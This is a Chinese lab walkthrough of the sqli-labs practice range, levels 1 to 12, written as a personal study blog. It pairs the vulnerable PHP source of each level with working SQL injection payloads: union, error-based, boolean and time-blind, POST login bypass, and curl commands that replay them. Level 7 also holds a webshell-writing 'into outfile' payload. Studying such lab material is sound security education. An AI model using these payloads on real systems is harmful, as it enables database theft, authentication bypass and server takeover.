# sqli-labs 基础篇（Less-1~20）全通关手写笔记 | 附源码分析+绕过思路

[TOC]

sqli-labs 是专门拿来练 SQL 注入的老靶场，前面二十关把闭合判断、联合查询、报错注入、盲注、POST 表单、请求头和 Cookie 注入这些基本功过了一遍。我是在本地 phpStudy 上搭的，一边翻源码一边发请求验证，踩了不少坑——第 7 关的 `into outfile` 直接被数据库配置挡住、第 17 关注入一次把 admin 的密码真给改了、第 15 关拿登录成功失败的图片当判据折腾了半天。整理成完整笔记，方便自己复盘，也给同入门的朋友做个参考。

---

## 前置环境说明

- **部署**：phpStudy 本地搭建，Apache + PHP + MySQL 5.7.26，源码在 `D:\bajiyubachang\phpstudy_pro\WWW\sqli-labs-master`，浏览器访问 `http://sql/`。
- **数据库**：`db-creds.inc` 里配的是 `root / 123456`，主库 `security`（`users` 表 13 行、`emails`、`referers`、`uagents`），挑战库 `challenges`。
- **工具**：浏览器、HackBar（改参数、编码）、Burp Suite（抓包改请求头和 POST 原始字节）、F12（改 Cookie、看 Console）、我自己写的 Python 脚本（标准库 `urllib` + `CookieJar`，负责批量发请求和抓回显）。
- **注释符约定**：地址栏里我习惯写 `--+`；等价写法是结尾用 `%23`（即 `#`）。下面 payload 里两种都会出现，效果一样。
- **另一个约定**：`group_concat(...,0x3a,...)` 里的 `0x3a` 是冒号，用来把账号和密码拼在一起看，省得两列对不上。
- 结合**脚本编程**，我还会使用一条命令在命令行**检验**注入

---

## 本篇通用的一条龙 payload 模板

刷前面这些关我发现，不管闭合怎么变，「爆库 → 爆表 → 爆列 → 爆值」这四步的语句是固定的。先把三套模板写在一起，后面每关我只改闭合方式和列数，读者照着套就行。

**A. 有回显位（联合查询）** —— 以单引号闭合、3 列为例：

```sql
-- 1 闭合探测：故意打乱引号，看报不报错
?id=1'
-- 2 猜列数：3 正常、4 报 Unknown column 说明是 3 列
?id=1' order by 3--+
?id=1' order by 4--+
-- 3 找回显位：id 用 -1 让前一条查不到，才轮到 union 的结果
?id=-1' union select 1,2,3--+
-- 4 当前库、版本、用户、数据目录
?id=-1' union select 1,database(),version()--+
?id=-1' union select 1,user(),@@datadir--+
-- 5 所有库名
?id=-1' union select 1,2,group_concat(schema_name) from information_schema.schemata--+
-- 6 指定库的表名
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
-- 7 指定表的列名（加 table_schema 是为了不串到别的库同名表）
?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'--+
-- 8 字段值，账号:密码一次拉全
?id=-1' union select 1,2,group_concat(username,0x3a,password) from security.users--+
```

**B. 没回显位但有 SQL 报错（报错注入）**：

```sql
?id=1' and extractvalue(1,concat(0x7e,(select database()),0x7e))--+
?id=1' and extractvalue(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e))--+
?id=1' and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1)--+
?id=1' and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1)--+
?id=1' and updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from security.users),0x7e),1)--+
-- floor + rand 双查询那套也能用
?id=1' and (select 1 from (select count(*),concat((select database()),floor(rand(0)*2))x from information_schema.tables group by x)a)--+
```

**C. 什么回显都没有（盲注）**：

```sql
-- 布尔：靠页面那句 You are in 出现与否判断
?id=1' and length(database())=8--+
?id=1' and left(database(),1)='s'--+
?id=1' and ascii(substr((select table_name from information_schema.tables where table_schema='security' limit 0,1),1,1))>100--+
-- 时间：靠响应耗时判断，注意用 and 别用 or
?id=1' and if(length(database())=8,sleep(3),1)--+
?id=1' and if(ascii(substr(database(),1,1))=115,sleep(3),1)--+
```

> 提醒一句：报错注入的回显最多 32 个字符，`group_concat` 拉长了会被截断，真要逐条看就加 `limit 0,1`、`limit 1,1` 换着来。这个坑我在第 5 关就撞上了。

---

## 逐关通关笔记

### 第 1 关：单引号字符型，联合查询入门

**1. 初见页面 & 初步判断**

页面提示 `Please input the ID as parameter with numeric value`，传 `?id=1` 回显 `Your Login name:Dumb`、`Your Password:Dumb`。我照习惯先敲个 `?id=1'`，页面立刻吐出 `You have an error in your SQL syntax; check the manual...`，说明单引号没被处理，直接进了 SQL。第一反应这关就是最基础的字符串闭合。

**2. 源码审计**

```php
$id=$_GET['id'];                                      // 参数直接接，没过滤
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";  // 漏洞行：单引号包住可控输入
$result=mysql_query($sql);
...
print_r(mysql_error());                               // 报错原样打印，等于把闭合方式送出来了
```

读的时候就两处可疑：一是 `$id` 从 `$_GET` 拿来一个字符都没动，二是查询失败时把 `mysql_error()` 打在页面上。后者对攻击者太友好了，我后面调闭合全靠它。

![image-20261207190125982](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261207190125982.png)

**3. 漏洞核心原因**

`id` 被当成字符串拼进 SQL。我传的 `'` 提前结束了字符串，后面写的东西就不再是数据而是 SQL 代码了。没有预编译、没有转义、没有类型强转，加上报错回显，等于门没锁还贴了张户型图。

**4. 最终 Payload & 复现步骤**

试错过程：先 `order by 3` 正常、`order by 4` 报 `Unknown column '4' in 'order clause'`，定下 3 列；再 `-1' union select 1,2,3--+`，页面变成 `Your Login name:2 / Your Password:3`，确认第 2、3 位是回显位。之后把 A 模板整套套上：

```sql
?id=1' order by 3--+
?id=-1' union select 1,2,3--+
?id=-1' union select 1,database(),version()--+
?id=-1' union select 1,user(),@@datadir--+
?id=-1' union select 1,2,group_concat(schema_name) from information_schema.schemata--+
?id=-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
?id=-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'--+
?id=-1' union select 1,2,group_concat(username,0x3a,password) from security.users--+
```

![image-20261207190426351](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261207190426351.png)

成功现象：依次拿到 `security / 5.7.26`、`root@localhost / ...\data\`、`information_schema,aa,...,security,...`、`emails,referers,uagents,users`、`id,username,password`、`Dumb:Dumb,Angelina:I-kill-you,Dummy:p@ssword,...admin4:admin4`。

**我是怎么检验的**

用 Python 脚本按关卡批量发 GET，把 `Your Login name:` 后面的内容抓出来比对。等价的命令行写法：

```bash
curl -s "http://sql/Less-1/?id=-1%27%20union%20select%201,database(),version()%23" | findstr /C:"Your Login name:"
# Your Login name:security
curl -s "http://sql/Less-1/?id=-1%27%20union%20select%201,2,group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=%27security%27%23" | findstr /C:"Your Password:"
# Your Password:emails,referers,uagents,users
```

脚本里我用的是 `#`（编码成 `%23`）收尾，和地址栏的 `--+` 等价，少踩一点空格被吃掉的坑。

![image-20261207192405310](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261207192405310.png)

**4. 本关复盘 & 踩坑记录**

最容易踩的是 `order by 4` 那一下页面空白，我第一反应以为靶场挂了，其实是列数超了报的错被套在页面里。第二个坑是忘了把 `id` 改成 `-1`，前一条 `SELECT` 还能查到 Dumb，页面永远只显示第一条结果，union 的数据出不来。以后遇到联合查询，优先确认三件事：闭合符、列数、回显位，然后再往上堆数据。

---

### 第 2 关：数字型，不用闭合引号

**1. 初见页面 & 初步判断**

界面和 1 关一模一样。我先试 `?id=1'`，页面**照样**回显 `Dumb / Dumb`，没有报错。愣了一下才反应过来：如果引号能进 SQL 又没被转义，正常情况下字符串拼接应该报错才对，这里没报，说明 `id` 根本没被引号包住，是数字型。

**2. 源码审计**

```php
$id=$_GET['id'];
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";  // 漏洞行：直接拼接，连引号都没有
```

对比 1 关就差一对单引号。数字型的好处是不用闭合，坏处是同样没有任何过滤。

**3. 漏洞核心原因**

SQL 里 `id=$id` 把输入当数值表达式，我写 `-1 union select ...` 时，MySQL 把它当成一个完整的查询来解析。没做 `intval()` 强转，也没用参数化，输入直接变成语句的一部分。

**4. 最终 Payload & 复现步骤**

试错：先 `?id=1 and 1=1` 正常、`?id=1 and 1=2` 空白，确认布尔可控；再 `order by 3` / `4` 定列数，然后直接套模板去掉引号：

```sql
?id=1 order by 3--+
?id=-1 union select 1,2,3--+
?id=-1 union select 1,database(),version()--+
?id=-1 union select 1,user(),@@datadir--+
?id=-1 union select 1,2,group_concat(schema_name) from information_schema.schemata--+
?id=-1 union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
?id=-1 union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'--+
?id=-1 union select 1,2,group_concat(username,0x3a,password) from security.users--+
```

**我是怎么验证的**

```bash
curl -s "http://sql/Less-2/?id=-1%20union%20select%201,database(),version()%23" | findstr /C:"Your Login name:"
# Your Login name:security
```

![image-20261207192430022](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261207192430022.png)

**5. 本关复盘 & 踩坑记录**

坑是我照着 1 关的记忆先加了单引号，白试了两分钟。以后遇到「加引号不报错」的情况，先怀疑数字型，用 `and 1=1` / `and 1=2` 探一下布尔再说。一句话：闭合方式靠试，别靠背。

---

### 第 3 关：单引号 + 一层括号

**1. 初见页面 & 初步判断**

`?id=1'` 报错，但报错内容里多了一段 `near '') LIMIT 0,1'`，我盯着那个多出来的 `)` 才明白：闭合不只是引号，后面还跟着括号。

**2. 源码审计**

```php
$id=$_GET['id'];
$sql="SELECT * FROM users WHERE id=('$id') LIMIT 0,1";  // 漏洞行：' 外面还套了一层 ()
```

读源码的重点是数括号：`('` 开头，就得用 `')` 收尾。

**3. 漏洞核心原因**

和第 1 关一样是字符串拼接，只是外层多包了一对括号。我如果只补 `'` 不补 `)`，SQL 括号不配对，一样报错，所以闭合串必须是 `')`。

**4. 最终 Payload & 复现步骤**

```sql
?id=1') order by 3--+
?id=-1') union select 1,2,3--+
?id=-1') union select 1,database(),version()--+
?id=-1') union select 1,user(),@@datadir--+
?id=-1') union select 1,2,group_concat(schema_name) from information_schema.schemata--+
?id=-1') union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
?id=-1') union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'--+
?id=-1') union select 1,2,group_concat(username,0x3a,password) from security.users--+
```

![image-20261207191200830](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261207191200830.png)

成功现象和 1 关一致，`security`、`emails,referers,uagents,users`、`Dumb:Dumb,...` 都出来了。

**我是怎么验证的**

```bash
curl -s "http://sql/Less-3/?id=-1%27%29%20union%20select%201,database(),version()%23" | findstr /C:"Your Login name:"
```

**5. 本关复盘 & 踩坑记录**

报错信息里那截 `near ...` 是白盒靶场最值钱的提示，我一开始没细看，白白多试了几种引号组合。以后但凡报错，先把 `near` 后面那段抄下来数括号和引号，比盲猜快得多。

---

### 第 4 关：双引号 + 括号

**1. 初见页面 & 初步判断**

`?id=1'` 不报错（单引号被当普通字符），换成 `?id=1"` 立刻报语法错。这关是双引号，而且报错里又带了括号。

**2. 源码审计**

```php
$id=$_GET['id'];
$id = '"' . $id . '"';                                // 注意这行：输入被双引号重新包了一遍
$sql="SELECT * FROM users WHERE id=($id) LIMIT 0,1";  // 漏洞行：(" ... ")
```

这关有个小陷阱：光看 `$sql` 那行会以为没引号，其实上一行把 `$id` 拼成了 `"xxx"`。所以我读源码时养成了往上翻两行的习惯。

**3. 漏洞核心原因**

PHP 先给输入套上双引号，再拼进带括号的 SQL。我要闭合的是 `"` 和 `)` 两个字符，顺序是 `")`。

**4. 最终 Payload & 复现步骤**

```sql
?id=1") order by 3--+
?id=-1") union select 1,2,3--+
?id=-1") union select 1,database(),version()--+
?id=-1") union select 1,user(),@@datadir--+
?id=-1") union select 1,2,group_concat(schema_name) from information_schema.schemata--+
?id=-1") union select 1,2,group_concat(table_name) from information_schema.tables where table_schema='security'--+
?id=-1") union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'--+
?id=-1") union select 1,2,group_concat(username,0x3a,password) from security.users--+
```

**我是怎么验证的**

```bash
curl -s "http://sql/Less-4/?id=-1%22%29%20union%20select%201,database(),version()%23" | findstr /C:"Your Login name:"
```

**5. 本关复盘 & 踩坑记录**

最大的坑是「变量被二次包裹」：只用 findstr 搜 `$sql` 那一行会漏判。以后看到 `$id = '"'.$id.'"'` 这种写法，先把它代入 SQL 再决定闭合串。

---

### 第 5 关：单引号，报错注入（没有回显位）

**1. 初见页面 & 初步判断**

`?id=1'` 报错，但 `?id=1` 只显示一句 `You are in...........`，没有账号密码那两行。我照 1 关的习惯上了 `union select 1,2,3`，页面还是那句 `You are in`，什么都没多出来——卡了好一会儿才想明白：这关压根不打印查询结果，联合查询拿不到回显位。

**2. 源码审计**

```php
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
$result=mysql_query($sql);
$row = mysql_fetch_array($result);
if($row) { echo 'You are in...........'; }   // 只有一句固定提示，不输出 $row
else     { print_r(mysql_error()); }          // 但报错照打，这是唯一的出口
```

关键在成功分支：查到了也只说「你在里面」，数据一个字不给。失败分支却把 `mysql_error()` 原样吐出来。这一进一出的差别，就是报错注入的入口。

**3. 漏洞核心原因**

数据回显被掐了，但错误回显没掐。`extractvalue` / `updatexml` 这类函数会把第二个参数当 XPath 解析，我塞进去的不是合法路径而是 `(select database())` 的结果，MySQL 报错时会把这个值一起带出来，等于借用报错通道传数据。

**4. 最终 Payload & 复现步骤**

试错：先 `?id=1' and extractvalue(1,concat(0x7e,(select database()),0x7e))--+`，页面冒出 `XPATH syntax error: '~security~'`，通道确认可用；再逐条换成爆库、爆表、爆列、爆值：

```sql
?id=1' and extractvalue(1,concat(0x7e,(select database()),0x7e))--+
?id=1' and extractvalue(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e))--+
?id=1' and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1)--+
?id=1' and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1)--+
?id=1' and updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from security.users),0x7e),1)--+
?id=1' and (select 1 from (select count(*),concat((select database()),floor(rand(0)*2))x from information_schema.tables group by x)a)--+
```

成功现象：`XPATH syntax error: '~emails,referers,uagents,users~'`、`Duplicate entry 'security1' for key ' '`（floor 那套）。要注意报错最多回 32 个字符，拉全量数据时得用 `limit 0,1` 一条条翻。

**我是怎么验证的**

```bash
curl -s "http://sql/Less-5/?id=1%27%20and%20updatexml(1,concat(0x7e,(select%20group_concat(table_name)%20from%20information_schema.tables%20where%20table_schema=%27security%27),0x7e),1)%23" | findstr /R /C:"XPATH syntax error[^<]*"
```

![image-20261209083604633](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209083604633.png)

**5. 本关复盘 & 踩坑记录**

我在这关卡最久，一直在拿联合查询硬怼。教训是：先分清「有没有回显位」再选武器——有回显位用 union，没回显位但有报错用报错函数，两样都没有才上盲注。另外 `floor(rand(0)*2)` 那套偶尔第一次不报错，多刷一次就出来了，别以为 payload 写错了。

---

### 第 6 关：双引号，报错注入

**1. 初见页面 & 初步判断**

和 5 关一样只有 `You are in`。`?id=1'` 没反应，`?id=1"` 报错，确定双引号闭合。

**2. 源码审计**

```php
$id = '"'.$id.'"';                                  // 双引号重新包裹
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1"; // 拼进去就是 id="..."
...
print_r(mysql_error());                            // 报错通道还在
```

**3. 漏洞核心原因**

闭合换成双引号，回显逻辑和 5 关完全一样：数据不给，报错给。所以套路照搬，只把闭合符从 `'` 换成 `"`。

**4. 最终 Payload & 复现步骤**

```sql
?id=1" and extractvalue(1,concat(0x7e,(select database()),0x7e))--+
?id=1" and extractvalue(1,concat(0x7e,(select group_concat(schema_name) from information_schema.schemata),0x7e))--+
?id=1" and updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema='security'),0x7e),1)--+
?id=1" and updatexml(1,concat(0x7e,(select group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'),0x7e),1)--+
?id=1" and updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password) from security.users),0x7e),1)--+
?id=1" and (select 1 from (select count(*),concat((select database()),floor(rand(0)*2))x from information_schema.tables group by x)a)--+
```

**我是怎么验证的**

```bash
curl -s "http://sql/Less-6/?id=1%22%20and%20extractvalue(1,concat(0x7e,(select%20database()),0x7e))%23" | findstr /R /C:"XPATH syntax error[^<]*"
# XPATH syntax error: '~security~'
```

![image-20261209083804482](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209083804482.png)

**5. 本关复盘 & 踩坑记录**

5、6 两关是同一套东西换了引号，我打完 5 关顺手把 payload 里的 `'` 全替换成 `"` 就过了。以后遇到「长得一模一样的关」，先 diff 源码再动手，能省一半时间。

---

### 第 7 关：`into outfile` 写文件——本机没能复现，改用布尔盲注

**1. 初见页面 & 初步判断**

页面提示 `You are in.... Use outfile......`，明摆着让用 `into outfile` 写 webshell。`?id=1'))` 能闭合（源码是 `(('$id'))`）。我先照标准写法拼了一条写文件的 payload，页面回了一句 `You have an error in your SQL syntax`。

**2. 源码审计**

```php
$sql="SELECT * FROM users WHERE id=(('$id')) LIMIT 0,1";
if($row)      { echo 'You are in.... Use outfile......'; }
else          { echo 'You have an error in your SQL syntax';  /* print_r(mysql_error()) 被注释掉了 */ }
```

这里有个特别坑的地方：**失败分支那句 `You have an error in your SQL syntax` 是写死的字符串，不是真实报错**。真实 `mysql_error()` 被注释了。所以页面显示「语法错误」时，我根本不知道是 SQL 写错了还是文件没写进去，排查了好一阵。

**3. 漏洞核心原因**

注入点本身没问题，`'))` 闭合后能拼任意 SQL。真正卡住的是 MySQL 服务端的配置，我查了一下：

```bash
mysql -uroot -p123456 -e "SHOW VARIABLES LIKE 'secure_file_priv';"
# secure_file_priv = NULL
```

`NULL` 表示**禁止所有导入导出**，`into outfile` / `dumpfile` 一律不执行。这是本机 phpStudy 的 MySQL 配置，不是关卡代码的问题。按理说标准解法是：

```sql
?id=-1')) union select 1,2,'<?php @eval($_POST[cmd]);?>' into outfile 'D:/.../WWW/sqli-labs-master/shell.php'--+
```

（这条标准思路参考了 [SQLi-Labs:Less32-Less37 / 博客园 ApricityJ](https://www.cnblogs.com/ApricityJ/p/13225520.html) 与 [SQL注入详解 32-37关 / CSDN](https://blog.csdn.net/weixin_45744814/article/details/120657452) 中关于 `into outfile` 写文件的描述；我本机因 `secure_file_priv=NULL` 没能跑通，按实情记录。）

**4. 最终 Payload & 复现步骤**

写文件这条路在我这台机器上放弃了，我改用布尔盲注证明注入点确实可用，并把数据一条条猜出来：

```sql
?id=1')) and length(database())=8--+              -- 真：You are in.... Use outfile......
?id=1')) and length(database())=9--+              -- 假：You have an error in your SQL syntax
?id=1')) and left(database(),1)='s'--+            -- 真
?id=1')) and ascii(substr((select table_name from information_schema.tables where table_schema='security' limit 0,1),1,1))>100--+
?id=1')) and if(ascii(substr((select group_concat(username,0x3a,password) from security.users),1,1))>64,sleep(3),1)--+
```

![image-20261209084356194](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209084356194.png)

**我是怎么验证的**

```bash
curl -s "http://sql/Less-7/?id=1%27%29%29%20and%20length(database())=8%23" | findstr /C:"Use outfile" /C:"You have an error"
# Use outfile
curl -s "http://sql/Less-7/?id=1%27%29%29%20and%20length(database())=9%23" | findstr /C:"Use outfile" /C:"You have an error"
# You have an error in your SQL syntax
```

真假两条回显截然不同，注入点是通的，只是拿不到 webshell。

![image-20261209090957218](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209090957218.png)

**5. 本关复盘 & 踩坑记录**

两个坑叠一块：一是 `secure_file_priv=NULL` 让标准解法在本机直接失效，二是失败分支写死的假报错误导判断。我最后是绕去查 MySQL 变量才定位到原因。这关按「本机未能复现 outfile」如实记下来，后面真正要靠写文件的场景，得先把 `my.ini` 里的 `secure_file_priv` 放开再重启 MySQL。以后遇到「页面报错但看不出错在哪」，先怀疑报错是不是写死的。

---

### 第 8 关：单引号布尔盲注

**1. 初见页面 & 初步判断**

`?id=1` 显示 `You are in...........`，`?id=1'` 什么都不显示。报错注入也被关了（源码里 `print_r(mysql_error())` 被注释），页面只剩「有 / 无」两种状态。

**2. 源码审计**

```php
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
if($row) { echo 'You are in...........'; }
else     { /* echo 和 print_r 全被注释掉 */ }
```

成功和失败的差别只有那句 `You are in`，其余全空。这就是布尔盲注的判据。

**3. 漏洞核心原因**

查询结果不回显、错误也不回显，但「查到没查到」这件事会改变页面内容。把要猜的数据塞进 `and` 后面的条件里，条件为真页面就有那句话，为假就空白，一位一位问下去就能把库名、表名、字段值都问出来。

**4. 最终 Payload & 复现步骤**

```sql
?id=1' and length(database())=8--+                            -- 真
?id=1' and length(database())=9--+                            -- 假
?id=1' and left(database(),1)='s'--+                          -- 第一位 s
?id=1' and ascii(substr(database(),1,1))=115--+               -- 115 = 's'
?id=1' and (select count(table_name) from information_schema.tables where table_schema='security')=4--+
?id=1' and ascii(substr((select table_name from information_schema.tables where table_schema='security' limit 0,1),1,1))>100--+
?id=1' and ascii(substr((select group_concat(username,0x3a,password) from security.users),1,1))>64--+
```

**我是怎么验证的**

脚本里我成对发请求，比较响应里有没有 `You are in`：

```bash
curl -s "http://sql/Less-8/?id=1%27%20and%20length(database())=8%23" | findstr /C:"You are in" | find /c /v ""   # 1
curl -s "http://sql/Less-8/?id=1%27%20and%20length(database())=9%23" | findstr /C:"You are in" | find /c /v ""   # 0
```

真要爆全量就写个循环，按 `ascii(substr(...))` 二分，几十次请求能拿下一个字符串。

**在浏览器里怎么操作**

地址栏 `http://sql/Less-8/?id=1' and length(database())=8--+`，看页面有没有那句 `You are in...........`。手工一位位猜太慢，我一般是 HackBar 里改参数、配合 F5 刷新看有没有字；真要跑全量还是写脚本快，浏览器这一路主要用来确认判据。

**5. 本关复盘 & 踩坑记录**

坑在「假条件不是报错，是空白」，我一开始老想找红色报错字，找了半天。以后确认盲注判据，先故意发一真一假两条，把两种页面状态截下来对比，后面所有猜测都基于这个差异。

---

### 第 9 关：单引号时间盲注

**1. 初见页面 & 初步判断**

`?id=1` 和 `?id=1'` 都显示 `You are in...........`，页面连真假都不给了。源码里失败分支的 `echo` 也被注释，等于布尔判据都没了，只能靠响应时间。

**2. 源码审计**

```php
$sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
if($row) { echo 'You are in...........'; }
else     { echo 'You are in...........';   // 两个分支输出一模一样
           //print_r(mysql_error()); }
```

我盯着源码看了一会儿才反应过来：成功和失败打印的是**同一句话**，设计成这样就是逼你用 `sleep()`。

**3. 漏洞核心原因**

页面内容完全不变，但 SQL 里的 `if(条件,sleep(3),1)` 会让条件成立时查询卡住几秒。响应时间成了唯一的信道。

**4. 最终 Payload & 复现步骤**

```sql
?id=1' and if(length(database())=8,sleep(3),1)--+                       -- 约 3 秒
?id=1' and if(length(database())=9,sleep(3),1)--+                       -- 立刻返回
?id=1' and if(ascii(substr(database(),1,1))=115,sleep(3),1)--+
?id=1' and if((select count(table_name) from information_schema.tables where table_schema='security')=4,sleep(3),1)--+
?id=1' and if(ascii(substr((select table_name from information_schema.tables where table_schema='security' limit 0,1),1,1))>100,sleep(3),1)--+
?id=1' and if(ascii(substr((select group_concat(username,0x3a,password) from security.users),1,1))>64,sleep(3),1)--+
```

**我是怎么验证的**

```bash
curl -s -o NUL -w "%{time_total}\n" "http://sql/Less-9/?id=1%27%20and%20if(length(database())=8,sleep(3),1)%23"

curl -s -o NUL -w "%{time_total}\n" "http://sql/Less-9/?id=1%27%20and%20if(length(database())=9,sleep(3),1)%23"
```

本机测得真条件 3.02 秒、假条件 0.03 秒，差异非常干净。

![image-20261209102251401](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209102251401.png)

**5. 本关复盘 & 踩坑记录**

我一开始顺手写了 `or if(...)`，结果 13 行用户每行都 sleep 一次，请求直接超时二十秒。改成 `and` 之后才干净。这条教训在第 15、16 关又撞了一次：盲注的条件一定要挂在 `and` 上，别用 `or` 扫全表。

---

### 第 10 关：双引号时间盲注

**1. 初见页面 & 初步判断**

和 9 关一模一样，两个分支输出同一句 `You are in`。`?id=1"` 才能闭合（源码把输入用双引号重新包了一遍）。

**2. 源码审计**

```php
$id = '"'.$id.'"';
$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";
if($row) { echo 'You are in...........'; } else { echo 'You are in...........'; }
```

**3. 漏洞核心原因**

同 9 关，只是闭合符换成双引号。

**4. 最终 Payload & 复现步骤**

```sql
?id=1" and if(length(database())=8,sleep(3),1)--+
?id=1" and if(length(database())=9,sleep(3),1)--+
?id=1" and if(ascii(substr(database(),1,1))=115,sleep(3),1)--+
?id=1" and if((select count(table_name) from information_schema.tables where table_schema='security')=4,sleep(3),1)--+
?id=1" and if(ascii(substr((select group_concat(username,0x3a,password) from security.users),1,1))>64,sleep(3),1)--+
```

**我是怎么验证的**

```bash
curl -s -o NUL -w "%{time_total}\n" "http://sql/Less-10/?id=1%22%20and%20if(length(database())=8,sleep(3),1)%23"

curl -s -o NUL -w "%{time_total}\n" "http://sql/Less-10/?id=1%22%20and%20if(length(database())=9,sleep(3),1)%23"
```

![image-20261209102155000](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209102155000.png)

**5. 本关复盘 & 踩坑记录**

没什么新坑，主要是确认「双引号包裹」这个二次拼接的套路在盲注关里也一样。以后看到 `$id = '"'.$id.'"'`，直接按 `"` 闭合准备。

---

### 第 11 关：POST 表单，单引号联合查询

**1. 初见页面 & 初步判断**

画风变了，是个登录框，两个字段 `uname` 和 `passwd`。我在用户名框里填了个 `'`，页面报 `You have an error in your SQL syntax`，说明 POST 数据同样没过滤。

**2. 源码审计**

```php
$uname=$_POST['uname']; $passwd=$_POST['passwd'];        // 两个都直接接
@$sql="SELECT username, password FROM users WHERE username='$uname' and password='$passwd' LIMIT 0,1";
                                                          // 漏洞行：两列查询，两个注入点
...
print_r(mysql_error());                                   // 报错回显还在
```

注意这关查的是 **2 列**（`username, password`），所以 union 只能给两列，别照搬前面 3 列那套。

**3. 漏洞核心原因**

POST 表单字段直接拼进 SQL，和第 1 关本质一样，只是参数从 URL 搬到了请求体。用户名一处就能闭合，`#` 把后面的 `and password=...` 全注释掉，密码框随便填。

**4. 最终 Payload & 复现步骤**

```text
uname=-1' union select 1,2#                                       passwd=x
uname=-1' union select database(),version()#                      passwd=x
uname=-1' union select user(),@@datadir#                          passwd=x
uname=-1' union select 1,group_concat(schema_name) from information_schema.schemata#     passwd=x
uname=-1' union select 1,group_concat(table_name) from information_schema.tables where table_schema='security'#  passwd=x
uname=-1' union select 1,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'#  passwd=x
uname=-1' union select group_concat(username),group_concat(password) from security.users#  passwd=x
uname=1' or 1=1#                                                  passwd=x   （万能密码，登录绕过）
```

成功现象：页面下方 `Your Login name:security / Your Password:5.7.26`，以及 `emails,referers,uagents,users`、`id,username,password`、`Dumb,Angelina,...` 那串账号密码。

![image-20261209105147953](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209105147953.png)

**我是怎么验证的**

```bash
curl -s -X POST "http://sql/Less-11/" --data-urlencode "uname=-1' union select database(),version()#" --data-urlencode "passwd=x" --data-urlencode "submit=Submit" | findstr /C:"Your Login name:" /C:"Your Password:"
```

![image-20261209105413085](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209105413085.png)

**5. 本关复盘 & 踩坑记录**

坑是列数，我第一下就甩了 `union select 1,2,3`，页面直接报错，回头看源码才发现查询只取两列。以后每换一个入口先 `order by` 数一遍列，别偷懒。另外 POST 里 `#` 比 `--+` 好使，不用操心空格。

---

### 第 12 关：POST，双引号 + 括号

**1. 初见页面 & 初步判断**

还是登录框，`uname=1'` 不报错，`uname=1"` 报错，报错里还带括号。

**2. 源码审计**

```php
$uname='"'.$uname.'"'; $passwd='"'.$passwd.'"';            // 两处都二次包裹
@$sql="SELECT username, password FROM users WHERE username=($uname) and password=($passwd) LIMIT 0,1";
```

代入后是 `username=("...") and password=("...")`，闭合串 `")`。

**3. 漏洞核心原因**

双引号加括号，两个字段都受影响；用户名一处闭合即可。

**4. 最终 Payload & 复现步骤**

```text
uname=-1") union select 1,2#                                      passwd=x
uname=-1") union select database(),version()#                     passwd=x
uname=-1") union select user(),@@datadir#                         passwd=x
uname=-1") union select 1,group_concat(schema_name) from information_schema.schemata#    passwd=x
uname=-1") union select 1,group_concat(table_name) from information_schema.tables where table_schema='security'#  passwd=x
uname=-1") union select 1,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema='security'#  passwd=x
uname=-1") union select group_concat(username),group_concat(password) from security.users#  passwd=x
```

![image-20261209110536723](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209110536723.png)

**我是怎么验证的**

```bash
curl -s -X POST "http://sql/Less-12/" -d "uname=-1%22%29%20union%20select%20database%28%29%2Cversion%28%29%23&passwd=x&submit=Submit" | findstr /C:"Your Login name:"
```

![image-20261209110959790](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261209110959790.png)

**在浏览器里怎么操作**

用户名框填 `-1") union select database(),version()#`，密码框随便填，点 `Submit`。括号和双引号别漏；HackBar 的 Post data 里同样填 `uname=-1") union select 1,2#&passwd=x&submit=Submit`。

**5. 本关复盘 & 踩坑记录**

